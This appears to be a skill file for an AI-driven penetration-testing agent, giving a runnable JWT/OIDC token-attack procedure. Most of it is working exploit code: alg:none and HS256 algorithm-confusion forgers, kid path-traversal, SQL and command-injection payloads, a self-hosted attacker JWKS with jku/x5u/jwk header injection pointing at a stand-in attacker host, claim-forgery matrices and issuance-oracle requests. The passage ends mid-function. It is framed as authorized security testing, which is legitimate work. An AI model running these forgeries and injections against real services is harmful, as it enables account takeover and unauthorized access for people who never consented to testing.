---
name: authentication-jwt
category: vulnerabilities
aliases: ["authentication-jwt"]
description: Executable JWT and OIDC token verification procedure - inventory and decode tokens, forge with algorithm confusion and header injection, test every claim on every acceptance path, break issuance, lifecycle and transitional flows, prove acceptance on the real endpoint, and hand the evidence to the platform.
depends_on: [oauth-oidc-attacks, session-security]
---

# Authentication / JWT / OIDC

Token verification is a predicate that every acceptance path evaluates for itself: allow if the
signature verifies under the key the server selects for the algorithm the server selects, and the
algorithm, token type, issuer, audience, expiry, subject binding, revocation state and
proof-of-possession binding all match this service, in this context. A JWT finding is one term of
that predicate missing, read from the attacker's token, or checked once and assumed afterwards.
The forgery alone is half a finding; the other half is the endpoint that accepted it and the effect
that followed. This skill runs both halves on a live target with `curl`, `python3` and `node`.

JWT/OIDC failures enable token forgery, claim confusion, cross-service acceptance and durable
account takeover. Do not trust headers, claims or token opacity without strict validation bound to
issuer, audience, key and context.

Surfaces in scope: web, mobile and API authentication using JWT (JWS/JWE) and OIDC/OAuth2 token
endpoints; access, ID and refresh tokens; device, PKCE and backchannel flows; first-party and
microservice verifiers, API gateways and JWKS distribution; SSO between federated apps;
transitional auth flows (password reset, step-up MFA, account recovery, email change); mobile deep
links that receive tokens or codes; and CI/CD token flows (workflow tokens, OIDC federation,
service-account JWTs).

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Algorithm read from the token | "The verifier chooses the algorithm, not the token" | A token re-signed as `none`, or an RSA token accepted as HS256 | Re-sign identical claims with `alg:none`, then HS256 keyed by the public key bytes |
| Algorithm confusion | "The key type fixes the algorithm" | RS256/ES256 token accepted after HS256 signing with the published key | Fetch the JWKS, convert the key to PEM, HMAC-sign with the PEM bytes |
| Key selection from the token | "`kid`, `jku`, `x5u`, `jwk` are server-side data" | `kid` traversal changes the key choice; `jku` host is fetched | Try `kid` traversal to an empty file first, then host your own JWKS |
| Signature checked, claims not | "A valid signature means a token for us" | Token from another issuer, audience or app accepted unchanged | Mint one claim variant at a time against the same endpoint |
| Token type confusion | "An ID token is a session token" | ID token accepted at an API; access token accepted at a userinfo or second app | Present each token type at every endpoint that consumes one |
| Key material derivable or default | "The signing secret is secret" | Empty/default secret, constant in a bundle, `kid` equal to a known hash | Hash constants, try the empty secret, grep bundles, APKs and images |
| Issuance is an oracle | "Only the login form issues tokens" | Refresh without the old token; header-only login; sign-up for any email; registration signatures | Delete credentials, change the subject, register instead of log in |
| Lifecycle not tracked | "Expiry, rotation and logout revoke" | Old refresh reusable; post-logout token valid; role change ignored | Replay after rotation, logout and downgrade |
| Session format not protected as parsed | "Signed means every byte is bound" | Boundary shift keeps the MAC valid; few variable bytes across sessions | Decode two sessions, diff, then shift one byte across a field boundary |
| Transport and storage leaks | "The token stays inside the app" | Token in URL, Referer, fragment, `postMessage` or browser storage | Grep bundles, recordings and page headers for `eyJ` |
| Transitional state kept client-side | "The server recorded the OTP/MFA result" | Post-gate endpoint answers after a failed OTP; a response field decides the step | Call the post-gate endpoint directly after the failure |
| Identity from a client header | "The identity header is set by the gateway" | `X-User-Id`/`X-Role` changes the result with the same token | Spoof and contradict identity headers next to a valid token |
| Proof of possession not enforced | "A bound token cannot be replayed" | `cnf.jkt` token accepted with no proof, or with another key's proof | Replay without proof, then with a different controlled key |
| Cross-service trust | "Every consumer validates audience and issuer the same way" | Token for service A accepted at B; gRPC or WebSocket handler skips checks | Build the token-type x audience x service matrix |
| Federation trust | "One IdP per application" | IdP mix-up, stale metadata, legacy redirect rules still accepted | Enumerate IdPs, metadata and historical redirect allowlists |
| Backend platform trust | "The SDK's rules are authorization" | Any authenticated principal reads the bucket or database path | Query the platform REST API directly with a minted token |
| Stacked or physical credentials | "Dismissing one credential leaves the others active" | Inner dismiss clears the outer lock on layered credential screens | Test every dismiss/cancel path on multi-layer credential UI |

## What this skill owns

| Question | Owner |
|---|---|
| Signature, algorithm, header, claim, lifecycle and issuance testing on the app side | this skill |
| Authorization code mechanics, `redirect_uri`, `state`/`nonce`, PKCE, mix-up, device code, dynamic registration | oauth-oidc-attacks, oauth |
| SAML and XML federation signature scope and wrapping | saml-security |
| Cookie name/domain/path precedence, SameSite, tossing, fixation, session lifetime | session-security |
| Routes with no authentication at all, identity headers at the edge | auth-bypass, trust-boundary-mapping |
| Object-level and function-level authorization once a valid token exists | idor, broken-function-level-authorization |
| Request signing and replay of signed API requests | request-signing-replay |
| Mobile app internals, IPC and deep-link handlers | mobile-app-reversing, android-dast-sast |

Ground rules, before any block below runs:

- Use two identities you control. When the mechanism needs a victim email, claim a mailbox you
  own (created with `obsidra_test_account`), never a real person's address.
- Prove with a read or with your own account. Do not change another principal's password, MFA
  state, email or recovery data to demonstrate a write.
- Redact token values in written evidence to structure plus a fixed-length placeholder; the
  platform traffic store keeps the originals with their own access control.
- A refusal that names a policy (403 with a reason, `invalid_audience`, `alg not allowed`) is
  evidence of a check; retry only variants that the message says are still open.

## Test 0: Inventory, capture and the token lab

Discovery is safe by GET only. Mutating transitional endpoints are inventoried from traffic and
bundles, never probed blind.

```bash
TARGET=https://app.example
# OIDC metadata, then the keys it names
for p in /.well-known/openid-configuration /oauth2/.well-known/openid-configuration \
         /.well-known/jwks.json /jwks.json /oauth/jwks /keys; do
  printf '%-52s ' "$p"
  curl -s -o /tmp/wk.json -w '%{http_code} %{size_download}\n' "$TARGET$p"
  jq -c '{issuer,authorization_endpoint,token_endpoint,jwks_uri,userinfo_endpoint}' /tmp/wk.json 2>/dev/null
done
# auth surface inventory: safe GET probes only. Mutating endpoints (/logout, /savepassword,
# /change-email, /change-password, /mfa/enroll, /mfa/disable) are tested authenticated in Test 12.
printf '%s\n' /authorize /token /introspect /device/code /login /callback /refresh /me /session \
  /impersonate /forgot-password /verify-code /challenge /step-up /account-settings /graphiql \
  /swagger /__token /health /_debug/ /_ah/login > /tmp/authpaths.txt
while read -r p; do printf '%-28s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "$TARGET$p"; done < /tmp/authpaths.txt
# internal and legacy surfaces are fuzzed, not guessed (the wordlist also carries /auth/, /api/v1/accounts/)
printf '%s\n' tapprd/ auth/identity/ _ah/login admin/ _debug/ graphiql swagger __token health \
  auth/ api/v1/accounts/ > /tmp/internalpaths.txt
ffuf -u "$TARGET/FUZZ" -w /tmp/internalpaths.txt -mc all -fc 404 -of json -o /tmp/authfuzz.json
jq -r '.results[] | "\(.status) \(.length) \(.url)"' /tmp/authfuzz.json
```

Capture the real token from the platform instead of retyping it. `traffic_search` filters by host
and a body substring of at least three characters; `traffic_get` returns the raw pair.

```bash
# platform: traffic_search(host="app.example", contains="auth", body_contains="eyJ", limit=10)
#           traffic_get(id="<row id from the index>")
# then extract from the raw request/response into a local file, one token per line
# tokens arrive in Authorization headers, Set-Cookie values, URL fragments and postMessage data
grep -oE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*' /tmp/raw_pair.txt | sort -u > /tmp/tokens.txt
wc -l /tmp/tokens.txt
```

Write the lab once. It is stdlib only, so it works in the shipped image, on a laptop and on a
jump host without PyJWT, jwt_tool or hashcat.

```bash
cat > /tmp/jwtlab.py <<'PY'
import base64, hashlib, hmac, json, sys

def b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

def b64d(seg):
    return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4))

def decode(token):
    head, body, _ = token.split(".")
    return json.loads(b64d(head)), json.loads(b64d(body))

def sign(header, claims, key=b"", alg=None):
    alg = alg or header.get("alg", "HS256")
    head = b64e(json.dumps(header, separators=(",", ":")).encode())
    body = b64e(json.dumps(claims, separators=(",", ":")).encode())
    signing_input = (head + "." + body).encode()
    if alg.lower() == "none":
        return head + "." + body + "."
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
              "HS512": hashlib.sha512}[alg]
    return head + "." + body + "." + b64e(hmac.new(key, signing_input, digest).digest())

def verify_hs(token, key):
    head, body, sig = token.split(".")
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
              "HS512": hashlib.sha512}[json.loads(b64d(head))["alg"]]
    want = hmac.new(key, (head + "." + body).encode(), digest).digest()
    return hmac.compare_digest(want, b64d(sig))

if __name__ == "__main__":
    if len(sys.argv) > 1:
        head, claims = decode(sys.argv[1])
        print("header:", json.dumps(head, indent=1))
        print("claims:", json.dumps(claims, indent=1))
    else:
        token = sys.stdin.read().strip()
        print(token)
PY
python3 /tmp/jwtlab.py "$(head -1 /tmp/tokens.txt)"
```

Read the anatomy before attacking it. Header: `alg`, `typ`, `kid`, `jku`, `x5u`, `jwk`, and
whether the token is JWS (signed) or JWE (encrypted, five segments); unencoded payload
(`"b64":false`) and critical headers (`"crit"`) change how a library treats signing input. Claims:
`iss`, `aud`, `azp`, `sub`, `scope`, `roles`, `exp`, `nbf`, `iat`, `email`, `email_verified`,
`cnf`, nonce and session identifiers. OAuth parameters are part of the inventory too: `state`,
`nonce`, `code_verifier`, `response_type`, `redirect_uri` and `client_id` name the flow and its
defenses, and the token endpoint may be mounted as `/token` or `/oauth/token`. Record which claims are present, which are absent, and which
differ between a privileged and an ordinary session.

```bash
# two controlled principals, so every differential has a legitimate side
# platform: obsidra_test_account(action="plan", host="app.example")
#           obsidra_test_account(action="register", host="app.example", max_accounts=2)
#           obsidra_test_account(action="reveal", id="<id>", reveal=true)  # credentials for login
# capture one token per role, then compare structure
n=0
while read -r tok; do
  n=$((n + 1)); echo "== token $n"; python3 /tmp/jwtlab.py "$tok" | head -30
done < /tmp/tokens.txt
```

Record the inventory as one fact before attacking: issuer, audience, algorithms in play, key
source, token lifetime, and every endpoint that accepted the token.

## Decision tree

Run top to bottom; stop at the first branch that accepts a forged or confused token, then complete
the proof and file.

1. Is there a token anywhere (`eyJ` in headers, cookies, URL, storage, recordings)?
   No: go to Test 7 (opaque session format) and Test 10 (identity headers). Yes: continue.
2. Decode it. Is the signature actually verified on the endpoint you care about?
   - Test 1 (`alg:none` variants). Accepted means stop: full forgery, no key needed.
   - Rejected with a named policy: note the policy and continue.
3. Is the algorithm asymmetric (RS, PS, ES)?
   - Test 2 (HS256 signed with the public key bytes) and Test 4 (`jku`/`x5u`/`jwk`) run next
     because they need no secret guess. Either acceptance is forgery.
4. Does the header carry `kid`, `jku`, `x5u` or `jwk`? Test 3 and Test 4 before anything else.
5. Mint the claim matrix (Test 5). Any unchecked claim (`aud`, `iss`, `typ`, `email_verified`,
   `role`, `scope`) is the cheapest remaining escalation; combine with a subject swap you control.
6. Is a second service, transport, tenant or protocol reachable? Test 10: the same token at every
   consumer, then tokens from A at B.
7. Is the token issued by the target itself? Test 6 (lifecycle) and Test 7 (issuance oracles).
8. Are there transitional endpoints (reset, step-up, recovery, verify, invite)? Test 12.
9. Is an OAuth/OIDC flow in scope? Test 11, then defer flow internals to oauth-oidc-attacks.
10. Does the product use a backend platform (Firebase, Supabase, Hasura, Amplify)? Test 14:
    the SDK's client-side gate is not the server's authorization.
11. Does a response carry `cnf`, or does the API advertise DPoP/mTLS? Test 9.
12. No JWT anywhere but session cookies exist? Test 7 session format, then session-security.

Ambiguous responses are resolved by the same rule everywhere: classify by status, byte length,
body hash and the semantic content of the body, in that order, and compare against the same
endpoint with the legitimate token in the same capture. A 401 means no credential was accepted; a
403 means the credential was accepted and authority was refused; a 400 or 500 on a token-shaped
input means parsing happened before authentication and is a lead, not a result.

## Test 1: Signature stripping and algorithm downgrade

One helper is reused by every later test. It prints status, byte length and body hash, so a body
change with an unchanged status is still visible.

```bash
TOKEN=$(head -1 /tmp/tokens.txt)
probe() {  # probe <token> [url]
  curl -s -o /tmp/body.out -w '%{http_code} %{size_download}\n' \
    -H "Authorization: Bearer $1" "${2:-$TARGET/api/me}"
  sha256sum /tmp/body.out | cut -c1-12
}
probe "$TOKEN"                       # control: the legitimate token
```

Mint the unsigned family, including the spellings a lenient library may normalise.

```bash
python3 - "$TOKEN" > /tmp/alg_none.txt <<'PY'
import json, sys
sys.path.insert(0, "/tmp")
import jwtlab
head, claims = jwtlab.decode(sys.argv[1])
for spelling in ("none", "None", "NONE", "nOnE", ""):
    h = dict(head, alg=spelling)
    h.pop("kid", None)
    print(spelling or "empty-alg", jwtlab.sign(h, claims, alg="none"))
# the no-dot variant some parsers accept as unsigned
h = dict(head, alg="none")
print("no-trailing-dot", jwtlab.sign(h, claims, alg="none").rstrip("."))
PY
while read -r label tok; do printf '%-16s ' "$label"; probe "$tok"; done < /tmp/alg_none.txt
```

Delivery matters as much as the token. If the header route is checked, try the cookie, query and
form routes with the same token.

```bash
NONE_TOKEN=$(awk '/^none /{print $2}' /tmp/alg_none.txt)
curl -s -o /dev/null -w 'cookie %{http_code} %{size_download}\n' -H "Cookie: session=$NONE_TOKEN" "$TARGET/api/me"
curl -s -o /dev/null -w 'query  %{http_code} %{size_download}\n' "$TARGET/api/me?access_token=$NONE_TOKEN"
curl -s -o /dev/null -w 'form   %{http_code} %{size_download}\n' -d "access_token=$NONE_TOKEN" "$TARGET/api/me"
```

`jwt_tool` automates the same family (`jwt_tool -X a`). It is an operator install, not a
prerequisite: the block above is the procedure, and it also covers the header spellings and
delivery points `jwt_tool` does not try.

Unencoded payloads are the same class with a different spelling: when the header carries
`"b64":false` and `"crit":["b64"]`, the payload segment is raw JSON and the signature covers
different bytes than a verifier that assumes base64url. Modify the payload, keep the signature, and
replay; a 200 with changed claims is signature scope, not a valid signature.

```bash
python3 - "$TOKEN" > /tmp/b64false.token <<'PY'
import base64, json, sys
sys.path.insert(0, "/tmp")
import jwtlab
head, claims = jwtlab.decode(sys.argv[1])
head["b64"] = False
head["crit"] = ["b64"]
claims = {**claims, "role": "admin"}
raw_head = base64.urlsafe_b64encode(json.dumps(head, separators=(",", ":")).encode()).rstrip(b"=").decode()
print(raw_head + "." + json.dumps(claims, separators=(",", ":")) + "." + sys.argv[1].split(".")[-1])
PY
probe "$(cat /tmp/b64false.token)"
```

## Test 2: Algorithm confusion

Fetch the key the server would choose (same `kid` as the captured token), turn it into PEM, and
sign HS256 with the PEM bytes as the HMAC secret.

```bash
JWKS_URI=$(curl -s "$TARGET/.well-known/openid-configuration" | jq -r .jwks_uri)
curl -s "$JWKS_URI" > /tmp/jwks.json
KID=$(python3 - "$TOKEN" <<'PY'
import sys
sys.path.insert(0, "/tmp")
import jwtlab
print(jwtlab.decode(sys.argv[1])[0].get("kid", ""))
PY
)
node -e '
const c = require("crypto"), fs = require("fs");
const jwks = JSON.parse(fs.readFileSync("/tmp/jwks.json", "utf8"));
const kid = process.argv[1];
const key = jwks.keys.find(k => k.kid === kid) || jwks.keys[0];
fs.writeFileSync("/tmp/pub.pem", c.createPublicKey({key, format: "jwk"}).export({type: "spki", format: "pem"}));
console.log("key", key.kid, key.kty);
' "$KID"
python3 - "$TOKEN" > /tmp/hs256_confusion.txt <<'PY'
import sys
sys.path.insert(0, "/tmp")
import jwtlab
pem = open("/tmp/pub.pem", "rb").read()
head, claims = jwtlab.decode(sys.argv[1])
for label, secret in (("pem-newline", pem), ("pem-stripped", pem.rstrip(b"\n")),
                      ("pem-crlf", pem.replace(b"\n", b"\r\n"))):
    h = {"alg": "HS256", "typ": "JWT", "kid": head.get("kid")}
    print(label, jwtlab.sign(h, claims, secret))
PY
while read -r label tok; do printf '%-14s ' "$label"; probe "$tok"; done < /tmp/hs256_confusion.txt
```

Variants that matter when the first attempt fails: the certificate PEM instead of the SPKI PEM,
the JWK JSON itself as the secret (some libraries serialise it), and for ES256 keys the raw
uncompressed point or the DER SPKI of the EC key. If the verifier accepts any HMAC variant keyed
by published material, the token is forgeable and Test 5 turns it into authority.

## Test 3: `kid` under attacker control

The header is a key selector, so it is also an injection point. Traversal to an empty file is the
cheapest: the HMAC key becomes the empty string. SQL and shell payloads apply where the `kid` is
concatenated into a lookup or a command.

```bash
python3 - "$TOKEN" > /tmp/kid_tokens.txt <<'PY'
import sys
sys.path.insert(0, "/tmp")
import jwtlab
head, claims = jwtlab.decode(sys.argv[1])
cases = {
    "dev-null-4": ("../../../../dev/null", b""),
    "dev-null-8": ("../../../../../../../../dev/null", b""),
    "absolute-null": ("/dev/null", b""),
    "sqli-union": ("x' UNION SELECT 'attacker-secret' -- ", b"attacker-secret"),
    "sqli-hash": ("x' UNION SELECT 'k' #", b"k"),
    "sqli-comment": ("x' || 'k", b"k"),
    "cmd-pipe": ("| id", b"k"),
    "cmd-subst": ("$(id)", b"k"),
    "template": ("{{7*7}}", b"k"),
}
for label, (kid, secret) in cases.items():
    h = {"alg": "HS256", "typ": "JWT", "kid": kid}
    print(label, jwtlab.sign(h, claims, secret))
PY
while read -r label tok; do printf '%-14s ' "$label"; probe "$tok"; done < /tmp/kid_tokens.txt
```

Interpretation: an accept on any traversal case means the server read a file it chose not to
protect; a 500 that echoes a SQL error, a template result, or command output means the `kid`
reached the interpreter and the finding is at least that injection, possibly RCE. A single 500
on the command case is a lead: retry with a time delay (`sleep 5`) and compare latency against the
baseline before claiming command execution.

## Test 4: Remote and inline key headers (`jku`, `x5u`, `jwk`)

Serve your own key set, then point the token at it. The target fetches server-side, so the URL must
be reachable from the target: an operator-controlled public host, or an internal address if an SSRF
path exists.

```bash
mkdir -p /tmp/attack/.well-known
node -e '
const c = require("crypto"), fs = require("fs");
const {publicKey, privateKey} = c.generateKeyPairSync("rsa", {modulusLength: 2048});
const jwk = publicKey.export({format: "jwk"});
Object.assign(jwk, {kid: "attacker", use: "sig", alg: "RS256"});
fs.writeFileSync("/tmp/attack/.well-known/jwks.json", JSON.stringify({keys: [jwk]}));
fs.writeFileSync("/tmp/attack/attacker-key.pem", privateKey.export({type: "pkcs8", format: "pem"}));
'
(cd /tmp/attack && nohup python3 -m http.server 8099 >/tmp/attack.log 2>&1 &)
curl -s -o /dev/null -w 'jwks served %{http_code}\n' http://127.0.0.1:8099/.well-known/jwks.json
```

Mint RS256 tokens carrying each header form, and the embedded-JWK form that needs no hosting.

```bash
cat > /tmp/mint_rs256.js <<'JS'
const c = require("crypto"), fs = require("fs");
const b64e = (b) => Buffer.from(b).toString("base64url");
const [claimsFile, extraJson] = process.argv.slice(2);
const claims = JSON.parse(fs.readFileSync(claimsFile, "utf8"));
const header = Object.assign({alg: "RS256", typ: "JWT"}, JSON.parse(extraJson));
const key = c.createPrivateKey(fs.readFileSync("/tmp/attack/attacker-key.pem"));
const input = b64e(JSON.stringify(header)) + "." + b64e(JSON.stringify(claims));
console.log(input + "." + c.sign("sha256", Buffer.from(input), key).toString("base64url"));
JS
python3 - "$TOKEN" > /tmp/claims.json <<'PY'
import json, sys
sys.path.insert(0, "/tmp")
import jwtlab
print(json.dumps(jwtlab.decode(sys.argv[1])[1]))
PY
node /tmp/mint_rs256.js /tmp/claims.json '{"kid":"attacker","jku":"http://127.0.0.1:8099/.well-known/jwks.json"}' > /tmp/jku.token
node /tmp/mint_rs256.js /tmp/claims.json '{"kid":"attacker","jku":"https://ATTACKER-HOST.example/.well-known/jwks.json"}' > /tmp/jku_public.token
probe "$(cat /tmp/jku.token)"; probe "$(cat /tmp/jku_public.token)"
# embedded JWK: no fetch, libraries that prefer inline keys trust it outright
python3 - <<'PY' > /tmp/jwk_header.json
import json
jwk = json.load(open("/tmp/attack/.well-known/jwks.json"))["keys"][0]
print(json.dumps({"kid": "attacker", "jwk": jwk}))
PY
node /tmp/mint_rs256.js /tmp/claims.json "$(cat /tmp/jwk_header.json)" > /tmp/jwk.token
probe "$(cat /tmp/jwk.token)"
```

`x5u` follows the same trust path through an X.509 chain. `openssl` is present wherever
`ca-certificates` is installed; if it is absent, `jwk` injection tests the same assumption without
a certificate.

```bash
openssl req -x509 -newkey rsa:2048 -nodes -keyout /tmp/attack/x5u-key.pem \
  -out /tmp/attack/x5u-cert.pem -days 1 -subj "/CN=attacker" 2>/dev/null
cp /tmp/attack/x5u-cert.pem /tmp/attack/.well-known/x5u.pem
node -e '
const c = require("crypto"), fs = require("fs");
const b64e = (b) => Buffer.from(b).toString("base64url");
const claims = JSON.parse(fs.readFileSync("/tmp/claims.json", "utf8"));
const header = {alg: "RS256", typ: "JWT", kid: "attacker",
  x5u: "http://127.0.0.1:8099/.well-known/x5u.pem"};
const key = c.createPrivateKey(fs.readFileSync("/tmp/attack/x5u-key.pem"));
const input = b64e(JSON.stringify(header)) + "." + b64e(JSON.stringify(claims));
console.log(input + "." + c.sign("sha256", Buffer.from(input), key).toString("base64url"));
' > /tmp/x5u.token
probe "$(cat /tmp/x5u.token)"
```

A `jku` that points at an internal address is also an SSRF: if the target fetches
`http://169.254.169.254/...` or an internal host in the `jku` field, record the request on your
listener and hand the SSRF to ssrf. Acceptance of any of these tokens is forgery with no key
material; write the claims to a controlled subject and complete Test 5.

## Test 5: Claim enforcement matrix

Once a forgery primitive exists, the matrix answers a different question: which claims does this
endpoint actually read? The harness below re-signs one claim at a time with the forgery secret and
prints a row per variant.

```bash
cat > /tmp/claim_matrix.py <<'PY'
import base64, hashlib, hmac, json, sys, time, urllib.error, urllib.request

def b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

def b64d(seg):
    return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4))

def sign(header, claims, key):
    head = b64e(json.dumps(header, separators=(",", ":")).encode())
    body = b64e(json.dumps(claims, separators=(",", ":")).encode())
    msg = (head + "." + body).encode()
    mac = hmac.new(key, msg, {"HS256": hashlib.sha256,
                              "HS384": hashlib.sha384,
                              "HS512": hashlib.sha512}[header.get("alg", "HS256")])
    return head + "." + body + "." + b64e(mac.digest())

def send(url, token, header="Authorization", prefix="Bearer "):
    req = urllib.request.Request(url, headers={header: prefix + token})
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            body = resp.read()
            return resp.status, len(body), hashlib.sha256(body).hexdigest()[:12]
    except urllib.error.HTTPError as exc:
        body = exc.read()
        return exc.code, len(body), hashlib.sha256(body).hexdigest()[:12]

if __name__ == "__main__":
    url, token, key = sys.argv[1], sys.argv[2], sys.argv[3].encode()
    head = json.loads(b64d(token.split(".")[0]))
    base = json.loads(b64d(token.split(".")[1]))
    now = int(time.time())
    variants = {
        "baseline": base,
        "sub-swap": {**base, "sub": "1"},
        "role-admin": {**base, "role": "admin", "scope": "admin"},
        "aud-wrong": {**base, "aud": "https://other.example"},
        "iss-wrong": {**base, "iss": "https://evil.example"},
        "exp-past": {**base, "exp": now - 3600},
        "nbf-future": {**base, "nbf": now + 3600},
        "email-unverified": {**base, "email_verified": False},
        "no-exp": {k: v for k, v in base.items() if k != "exp"},
    }
    print("variant             status  bytes  sha12")
    for name, claims in variants.items():
        tok = sign(head, claims, key)
        try:
            status, size, sha = send(url, tok)
        except Exception as exc:
            status, size, sha = "ERR", str(exc)[:60], ""
        print(f"{name:20} {status:<6} {size:<6} {sha}")
PY
# key is the forgery secret: empty for Test 1, PEM bytes for Test 2, attacker secret for Test 3
python3 /tmp/claim_matrix.py "$TARGET/api/me" "$TOKEN" ""
```

Read the table by diffing against the baseline row. A variant that keeps the baseline status,
length and hash is unchecked on this endpoint. A variant that changes to 403 is checked and the
endpoint is honest for it. For asymmetric forgeries, mint with `node /tmp/mint_rs256.js` and the
same claim sets; the table logic is unchanged.

When no forgery primitive exists yet, run the same matrix with tokens the server issued in
different contexts, which answers the adjacent question: which token types and audiences does this
endpoint accept?

```bash
python3 - <<'PY'
import sys
sys.path.insert(0, "/tmp")
import claim_matrix as cm
url = "https://app.example/api/me"
for line in open("/tmp/tokens_labelled.tsv"):
    label, token = line.rstrip("\n").split("\t", 1)
    print(f"{label:24} {cm.send(url, token)}")
PY
```

Capture at least: one access token, one ID token, one refresh token, one token from a second app or
client id, one token from a second tenant, and one expired token kept from an earlier session. The
line that is accepted where it should not be is the finding.

Claim-specific procedures that fall out of the matrix:

**`email_verified` gap.** A backend that trusts `email` and ignores `email_verified` accepts an
identity from any IdP account that can add an unverified address. Test with a mailbox you own.

```bash
API_KEY=$(curl -s "$TARGET/app.js" | grep -oE 'AIza[0-9A-Za-z_-]{35}' | head -1)
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox@example.test","password":"Lab-Passw0rd-1","returnSecureToken":true}' \
  | jq -r '.idToken' > /tmp/firebase_unverified.token
python3 /tmp/jwtlab.py "$(cat /tmp/firebase_unverified.token)" | grep -E 'email|verified'
# then send that token wherever the app accepts its own tokens
probe "$(cat /tmp/firebase_unverified.token)"
```

**Social-login app confusion.** The relying party must check the token was issued to its own app id.

```bash
# Facebook: debug_token needs an app token; compare app_id with the RP's own app id
curl -s "https://graph.facebook.com/debug_token?input_token=$SOCIAL_TOKEN&access_token=$APP_TOKEN" \
  | jq '.data | {app_id, user_id, expires_at, is_valid}'
# Google: tokeninfo reports aud and azp (authorized party)
curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=$SOCIAL_TOKEN" | jq '{aud, azp, sub, email, email_verified}'
# GitHub: the token is just a bearer credential
curl -s -H "Authorization: token $SOCIAL_TOKEN" https://api.github.com/user | jq '{login, id}'
```

**Clock tolerance.** Send `exp` in the past in steps and keep the first accepted one; 300 seconds of
tolerance is common and turns a short-lived token into a longer replay window.

```bash
python3 - "$TOKEN" > /tmp/clock.txt <<'PY'
import sys, time
sys.path.insert(0, "/tmp")
import jwtlab
head, claims = jwtlab.decode(sys.argv[1])
for skew in (60, 300, 900, 3600, 86400):
    print(skew, jwtlab.sign(head, {**claims, "exp": int(time.time()) - skew}, b""))
PY
while read -r skew tok; do printf 'exp-%ss ' "$skew"; probe "$tok"; done < /tmp/clock.txt
```

**`typ` confusion.** Same JWT, different context: change `typ` to `at+jwt`/`JWT` and present it at
the endpoint that expects the other type. Services that verify signature only will accept it.

**Subject swap to your second controlled principal.** A forged token whose `sub` is account B and
whose response is B's data is the whole finding, and it is safe because B is yours.

## Test 6: Token lifecycle

Lifecycle claims fail in one direction: a state change that should invalidate a token does not.
Every test below is the same shape - capture a token, make the state change, replay the token, and
compare with a fresh token from the new state.

```bash
# refresh rotation: use the refresh token once, then replay the old one
curl -s -X POST "$TARGET/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "grant_type=refresh_token&refresh_token=$RT1&client_id=$CLIENT_ID" -o /tmp/r1.json
RT2=$(jq -r .refresh_token /tmp/r1.json)
curl -s -X POST "$TARGET/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "grant_type=refresh_token&refresh_token=$RT1&client_id=$CLIENT_ID" -o /tmp/r2.json
jq -c '{err: .error, token: (.access_token != null)}' /tmp/r2.json   # token true = no rotation
# cross-client reuse: take client A's refresh token to client B's token endpoint
curl -s -X POST "$TARGET/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "grant_type=refresh_token&refresh_token=$RT1&client_id=$OTHER_CLIENT_ID" | jq -c '{error, scope}'
# logout then replay
curl -s -b /tmp/cookies.txt "$TARGET/logout" -o /dev/null -w 'logout %{http_code}\n'
probe "$TOKEN"        # still 200/identical body = logout did not invalidate
# revocation then introspect
curl -s -X POST "$TARGET/oauth/revoke" -d "token=$TOKEN&client_id=$CLIENT_ID" -o /dev/null -w 'revoke %{http_code}\n'
curl -s -X POST "$TARGET/oauth/introspect" -d "token=$TOKEN" | jq -c '{active, scope, sub}'
```

Role and permission changes are tested the same way with your own account: capture a privileged
request, downgrade the account through the product's own flow, replay the captured request, then
compare against a fresh login. A server that caches the old authorization answer is showing ACL
staleness, and the finding is the replay after the downgrade, not the initial request.

Token supersession: after an email change, password change, recovery completion or new login,
replay every older token from that account. The expected behaviour is that prior tokens die; the
common behaviour is that they do not.

## Test 7: Issuance oracles and session formats

Issuance is where tokens enter the world, so it is where a token can be minted for the wrong
principal without any cryptography.

```bash
# refresh/issue endpoint that trusts the body subject instead of the presented credential
curl -s -X POST "$TARGET/refresh/tokenlogin" -H 'Content-Type: application/json' \
  -d '{"username":"account-b@example.test"}' | jq -c '{token: (.access_token // .token), sub: .sub}'
# login with a degenerate verification mode: empty password, type/mode values 0, -1, 1, null
curl -s -X POST "$TARGET/api/login" -H 'Content-Type: text/xml' \
  --data '<login><username>admin</username><password></password><scode type="0"></scode></login>' \
  -o /tmp/login.out -w '%{http_code} %{size_download}\n'
grep -oiE '(token|bearer|session)[^,}]{0,80}' /tmp/login.out | head
# header-only issuance: no password in the body, identity claimed by a header
curl -s -X POST "$TARGET/clientscan.api/API/Common/login" \
  -H "UserName: account-b@example.test" -H 'Content-Type: application/json' -d '{}' \
  | jq -c '{token: (.token // .access_token)}'
```

Registration and activation flows sign attacker-supplied content. When the signed format matches
the session format, registration is a signing oracle: register with the target bytes in a
profile field, receive the signed artifact, then use it as the session.

```bash
# registration signing oracle: does the activation token share the session token format?
curl -s -X POST "$TARGET/api/register" -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox@example.test","username":"labuser","name":"labuser"}' -o /tmp/reg.json
jq -r '.. | strings | select(test("eyJ|^[A-Za-z0-9+/=_-]{20,}$"))' /tmp/reg.json | head -5
# compare the two formats structurally - same segments, same signing scheme?
python3 /tmp/jwtlab.py "$(jq -r '.activation_token // empty' /tmp/reg.json)" 2>/dev/null | head -5
```

Session formats that are not JWT deserve the same decode-and-diff discipline.

```bash
cat > /tmp/delim.py <<'PY'
import base64, hashlib

def mint(user, ts, key=b"server-key"):
    body = user + ".." + ts
    mac = hashlib.sha256(key + body.encode()).hexdigest()[:16]
    return base64.b64encode((body + ".." + mac).encode()).decode()

def parse(token):
    return base64.b64decode(token).decode().split("..")

def boundary_shift(token, drop=1):
    user, ts, mac = parse(token)
    moved, user = user[-drop:], user[:-drop]
